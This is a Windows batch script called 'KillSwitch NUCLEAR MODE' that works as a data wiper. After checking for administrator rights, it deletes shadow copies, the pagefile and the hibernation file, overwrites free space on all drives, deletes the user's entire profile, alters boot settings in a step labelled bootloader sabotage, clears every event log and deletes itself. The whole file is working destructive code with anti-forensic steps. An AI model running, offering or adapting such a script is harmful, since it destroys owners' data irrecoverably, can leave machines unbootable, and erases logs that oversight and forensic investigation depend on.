@echo off
REM KillSwitch - Windows NUCLEAR HARDENED MODE
REM Author: castilloworks.ai | Signature: # cwrks.ai

REM Check for admin rights
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo [KILLSWITCH] ERROR: Must be run as administrator.
    pause
    exit /b
)

echo [KILLSWITCH] Running Windows KillSwitch in NUCLEAR MODE...
timeout /t 3

REM Disable system restore and shadow copies
wmic shadowcopy delete
vssadmin delete shadows /all /quiet

REM Disable hibernation and delete pagefile + hibernation files
powercfg -h off
del /f /s /q %SystemDrive%\hiberfil.sys
del /f /s /q %SystemDrive%\pagefile.sys

REM Overwrite all available free space
for %%D in (C D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    if exist %%D:\ (
        cipher /w:%%D:\
    )
)

REM Wipe user directories
takeown /f "%USERPROFILE%" /r /d y
icacls "%USERPROFILE%" /grant administrators:F /t
del /f /s /q "%USERPROFILE%\*"

REM Bootloader sabotage
bcdedit /set {default} bootstatuspolicy ignoreallfailures
bcdedit /deletevalue {current} safeboot
bootsect /nt60 SYS /mbr

REM Clear all event logs
for /F "tokens=*" %%1 in ('wevtutil.exe el') do wevtutil.exe cl "%%1"

REM Breadcrumb tag (non-executing)
REM KillSwitch Windows NUCLEAR v3 — attribution: castilloworks.ai
REM # cwrks.ai

REM Self-destruct
del "%~f0"
